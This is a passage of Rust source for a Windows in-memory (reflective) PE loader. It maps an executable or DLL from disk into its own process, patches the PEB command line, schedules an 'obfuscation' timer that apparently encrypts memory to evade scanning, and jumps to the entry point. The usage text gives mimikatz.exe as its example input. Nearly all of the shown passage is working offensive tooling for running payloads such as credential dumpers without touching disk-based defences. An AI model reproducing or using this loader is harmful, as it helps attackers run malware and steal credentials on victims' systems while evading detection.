            pImgTlsCallback = pImgTlsCallback.add(1);
        }
        #[cfg(feature = "std_debug")]
        PRINT!("[+] DONE \n");
    }

    // 10. Fetch exported function if -fptr was passed
    let mut pExportedFuncAddress: PVOID = core::ptr::null_mut();
    if (*(*pPeHdrs).pEntryExportDataDir).Size != 0
        && (*(*pPeHdrs).pEntryExportDataDir).VirtualAddress != 0 {
        if let Some(func_name) = cExportedFuncName {
            pExportedFuncAddress = FetchExportedFunctionAddress(
                (*pPeHdrs).pEntryExportDataDir,
                pPeBaseAddress as ULONG_PTR,
                func_name,
            );
        }
    }

    // 11. Patch PEB CommandLine so the PE sees correct arguments
    FixArguments(cArguments);

    // 12. Calculate entry point
    pEntryPoint = (pPeBaseAddress as ULONG_PTR + (*(*pPeHdrs).pImgNtHdrs).OptionalHeader.AddressOfEntryPoint as ULONG_PTR) as PVOID;

    // 13. Create timer queue
    g_hTimerQueue = CreateTimerQueue();
    if g_hTimerQueue.is_null() {
        PRINT_WINAPI_ERR!("CreateTimerQueue");
        return FALSE;
    }

    // 14. Schedule first encryption timer
    if CreateTimerQueueTimer(
        &mut g_hTimer,
        g_hTimerQueue,
        Some(ObfuscationTimerCallback),
        core::ptr::null_mut(),
        EXEC_WAIT * 1000,
        0x00,
        0x00,
    ) == FALSE {
        PRINT_WINAPI_ERR!("CreateTimerQueueTimer");
        return FALSE;
    }

    #[cfg(feature = "std_debug")]
    PRINT!("[*] Executing Entry Point [ 0x%p ]:\n\n", pEntryPoint as u64);

    // 15. Execute the PE entry point
    if ((*(*pPeHdrs).pImgNtHdrs).FileHeader.Characteristics & IMAGE_FILE_DLL) != 0 {
        // DLL: call DllMain
        let dllmain: DLLMAIN = core::mem::transmute(pEntryPoint);
        dllmain(pPeBaseAddress as winapi::shared::minwindef::HINSTANCE, DLL_PROCESS_ATTACH, core::ptr::null_mut());
        // If exported function was specified, run it in a thread
        if !pExportedFuncAddress.is_null() {
            let hThread = winapi::um::processthreadsapi::CreateThread(
                core::ptr::null_mut(), 0,
                core::mem::transmute(pExportedFuncAddress),
                core::ptr::null_mut(), 0, core::ptr::null_mut(),
            );
            if !hThread.is_null() { WaitForSingleObject(hThread, INFINITE); }
        }
    } else {
        // EXE: call entry point
        let entry: unsafe extern "system" fn() = core::mem::transmute(pEntryPoint);
        entry();
    }

    TRUE
}

// ============================================================================
// HandleCmdLineArgs (from LocalPeExec)
// ============================================================================

static mut PARM_BUFFER: [c_char; 1024 * 2] = [0; 1024 * 2];

#[allow(non_snake_case)]
unsafe fn HandleCmdLineArgs(
    argc: c_int, argv: *mut *mut c_char,
    ppe_arg: *mut *mut c_char, pfptr_arg: *mut *mut c_char, pparm_arg: *mut *mut c_char,
) {
    let mut pe_arg:   *mut c_char = core::ptr::null_mut();
    let mut fptr_arg: *mut c_char = core::ptr::null_mut();
    let mut parm_arg: *mut c_char = core::ptr::null_mut();
    let mut i: c_int = 1;
    while i < argc {
        let arg = *argv.add(i as usize);
        if strcmp(arg, "-pe\0".as_ptr() as *const c_char) == 0 && i + 1 < argc {
            i += 1; pe_arg = *argv.add(i as usize);
        } else if strcmp(arg, "-fptr\0".as_ptr() as *const c_char) == 0 && i + 1 < argc {
            i += 1; fptr_arg = *argv.add(i as usize);
        } else if strcmp(arg, "-parm\0".as_ptr() as *const c_char) == 0 && i + 1 < argc {
            i += 1;
            parm_arg = PARM_BUFFER.as_mut_ptr();
            strcpy(parm_arg, *argv.add(i as usize));
            while i + 1 < argc {
                let next = *argv.add((i + 1) as usize);
                if *next == b'-' as c_char { break; }
                strcat(parm_arg, " \0".as_ptr() as *const c_char);
                strcat(parm_arg, next);
                i += 1;
            }
        }
        i += 1;
    }
    *ppe_arg = pe_arg; *pfptr_arg = fptr_arg; *pparm_arg = parm_arg;
}

#[allow(non_snake_case)]
unsafe fn GET_FILENAME(path: *const c_char) -> *const c_char {
    let last = strrchr(path, b'\\' as c_int);
    if last.is_null() { path } else { last.add(1) }
}

// ============================================================================
// ENTRY POINT
// ============================================================================

#[unsafe(no_mangle)]
pub extern "C" fn mainCRTStartup() -> ! {
    unsafe {
        #[cfg(feature = "std_debug")]
        crate::debug::CreateDebugConsole();

        static mut ARGV_BUFS: [[c_char; 260]; 64] = [[0; 260]; 64];
        static mut ARGV_PTRS: [*mut c_char; 65] = [core::ptr::null_mut(); 65];

        let mut argc: c_int = 0;
        let argv_w = CommandLineToArgvW(GetCommandLineW(), &mut argc);
        if argv_w.is_null() || argc < 1 { ExitProcess(1); unreachable!(); }

        let n = if argc as usize > 64 { 64 } else { argc as usize };
        for j in 0..n {
            let wide = *argv_w.add(j);
            let mut k = 0usize;
            while k < 259 {
                let wc = *wide.add(k);
                if wc == 0 { break; }
                ARGV_BUFS[j][k] = wc as c_char;
                k += 1;
            }
            ARGV_BUFS[j][k] = 0;
            ARGV_PTRS[j] = ARGV_BUFS[j].as_mut_ptr();
        }
        ARGV_PTRS[n] = core::ptr::null_mut();
        LocalFree(argv_w as *mut _);

        let mut pe_arg:   *mut c_char = core::ptr::null_mut();
        let mut fptr_arg: *mut c_char = core::ptr::null_mut();
        let mut parm_arg: *mut c_char = core::ptr::null_mut();
        HandleCmdLineArgs(argc, ARGV_PTRS.as_mut_ptr(), &mut pe_arg, &mut fptr_arg, &mut parm_arg);

        if pe_arg.is_null() {
            let exe = GET_FILENAME(ARGV_PTRS[0]);
            #[cfg(feature = "std_debug")] {
                PRINT!("[!] Usage: %s -pe <Input PE> -fptr <*optional*: Exported function> -parm <*optional*: Arguments to pass> \n", exe);
                PRINT!("\t<i> e.g. %s -pe mimikatz.exe -parm coffee exit\n", exe);
                PRINT!("\t<i> e.g. %s -pe DllMsgBox.dll -fptr HelloWorld \n", exe);
            }
            ExitProcess((-1i32) as u32);
            unreachable!();
        }

        let mut pFileBuffer: PBYTE = core::ptr::null_mut();
        let mut dwFileSize: DWORD = 0x00;
        let mut PeHdrStruct: PE_HDRS = zeroed();

        #[cfg(feature = "std_debug")]
        PRINT!("[i] Reading %s from disk ... ", GET_FILENAME(pe_arg));
        if ReadFileFromDisk(pe_arg, &mut pFileBuffer, &mut dwFileSize) == FALSE {
            ExitProcess((-1i32) as u32);
            unreachable!();
        }
        #[cfg(feature = "std_debug")]
        PRINT!("[+] Done \n");

        if InitializePeStruct(&mut PeHdrStruct, pFileBuffer, dwFileSize) == FALSE {
            ExitProcess((-1i32) as u32);
            unreachable!();
        }

        let exported = if fptr_arg.is_null() { None } else { Some(fptr_arg as LPCSTR) };
        let parms    = if parm_arg.is_null() { None } else { Some(parm_arg as LPCSTR) };

        InjectLocalPE(&mut PeHdrStruct, exported, parms);

        HeapFree(GetProcessHeap(), 0, pFileBuffer as *mut _);
        WaitForSingleObject(-1isize as HANDLE, INFINITE);

        ExitProcess(0);
        unreachable!();
    }
}

// ============================================================================
// PANIC HANDLER
// ============================================================================

#[panic_handler]
fn panic(_info: &PanicInfo) -> ! {
    loop {}
}
